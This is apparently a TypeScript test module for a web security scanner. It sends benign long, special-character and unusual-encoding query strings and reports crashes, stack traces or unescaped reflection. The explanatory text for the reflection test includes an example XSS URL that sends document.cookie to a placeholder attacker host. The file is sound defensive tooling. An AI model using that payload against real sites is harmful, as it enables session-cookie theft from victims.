import type { TestCase } from "../types";

/**
 * Long-input test: send a large but bounded query string and observe whether
 * the server returns a sensible response. We never POST oversized bodies and
 * we cap the payload size well below typical server limits.
 */
export const longInputTest: TestCase = {
  id: "input.long-string",
  name: "Long input handling",
  description:
    "Sends a long (but bounded) query string and checks for crashes, 5xx errors, or stack traces.",
  category: "input",
  async run({ probe }) {
    const payload = "A".repeat(2048);
    const resp = await probe({ query: { q: payload } });

    if (resp.status >= 500) {
      return {
        status: "fail",
        riskLevel: "high",
        message: `Server returned ${resp.status} for a long input.`,
        details:
          "A 5xx response to a moderately long query suggests missing input length validation upstream.",
        suggestedFix:
          "Validate and bound query parameter lengths before processing. Return 400 for oversized inputs.",
        exploitScenario:
          "An attacker can script repeated long-input requests to exhaust memory, CPU, or worker threads — a cheap denial-of-service. In some stacks, oversized inputs also trigger buffer-handling bugs that escalate from a crash into RCE or memory disclosure.",
      };
    }
    if (/stack trace|at \w+\.\w+ \(|Traceback \(most recent call last\)/i.test(resp.body)) {
      return {
        status: "fail",
        riskLevel: "high",
        message: "Long input produced a stack trace in the response body.",
        details: "Stack traces leak internal structure and aid attackers.",
        suggestedFix: "Disable verbose errors in production; return generic 4xx/5xx pages.",
        exploitScenario:
          "Stack traces reveal framework versions, file paths, and internal function names. An attacker uses this fingerprint to look up known CVEs for the exact library versions and to map the codebase before targeting endpoints.",
      };
    }
    return {
      status: "pass",
      riskLevel: "low",
      message: `Server handled a 2 KB query input cleanly (status ${resp.status}).`,
    };
  },
};

/**
 * Sends a benign set of special characters in a query parameter. We are NOT
 * trying to exploit anything — we are checking that the server does not crash
 * and does not echo unsanitised content with a text/html content type.
 */
export const specialCharsTest: TestCase = {
  id: "input.special-characters",
  name: "Special character handling",
  description:
    "Sends a benign mix of special characters and checks for crashes or unsanitised reflection.",
  category: "input",
  async run({ probe }) {
    const marker = "wrl-marker-" + Math.random().toString(36).slice(2, 10);
    const payload = `<${marker}>"'&;|`;
    const resp = await probe({ query: { q: payload } });

    if (resp.status >= 500) {
      return {
        status: "fail",
        riskLevel: "medium",
        message: `Server returned ${resp.status} for special characters.`,
        suggestedFix: "Sanitise/escape input; return 400 instead of crashing.",
        exploitScenario:
          "Crashing on quoted/angle-bracket input often signals broken parsers downstream. Attackers iterate on the same payload to find the exact character that triggers SQL/NoSQL injection, command injection, or template-engine evaluation.",
      };
    }

    const ct = resp.headers["content-type"] ?? "";
    const reflectedRaw = resp.body.includes(`<${marker}>`);
    if (reflectedRaw && /text\/html/i.test(ct)) {
      return {
        status: "warning",
        riskLevel: "medium",
        message: "Special characters were reflected unescaped in an HTML response.",
        details:
          "The literal '<' character was echoed without HTML-encoding. This can enable XSS if user input is reflected.",
        suggestedFix:
          "HTML-encode user input on output (e.g. &lt; for <) or use a templating engine that auto-escapes.",
        exploitScenario:
          "An attacker crafts a URL like ?q=<script>fetch('//evil.tld/?c='+document.cookie)</script> and tricks a victim into clicking it. The browser executes the injected script in the site's origin — stealing session cookies, performing actions as the victim, or pivoting to internal services.",
      };
    }
    return {
      status: "pass",
      riskLevel: "low",
      message: "No unsafe reflection of special characters detected.",
    };
  },
};

/**
 * Unexpected encoding: send a UTF-8 emoji, percent-encoded bytes, and a BOM.
 * We just want to know the server doesn't 500 on uncommon-but-valid inputs.
 */
export const encodingTest: TestCase = {
  id: "input.unexpected-encoding",
  name: "Unexpected encoding inputs",
  description:
    "Sends emoji, percent-encoded bytes, and a UTF-8 BOM to verify resilient decoding.",
  category: "input",
  async run({ probe }) {
    const resp = await probe({
      query: { q: "\uFEFF✓%E2%9C%93" },
      headers: { "Accept-Charset": "utf-8" },
    });
    if (resp.status >= 500) {
      return {
        status: "fail",
        riskLevel: "medium",
        message: `Server returned ${resp.status} for unusual encoding input.`,
        suggestedFix:
          "Use a UTF-8 safe parser; do not assume ASCII-only input.",
        exploitScenario:
          "Encoding bugs are a common gateway to filter bypass: an attacker uses overlong UTF-8, mixed-case percent encoding, or BOMs to slip payloads past WAFs and input validators that decode differently than the application core.",
      };
    }
    return {
      status: "pass",
      riskLevel: "low",
      message: `Server accepted unusual encoding cleanly (status ${resp.status}).`,
    };
  },
};
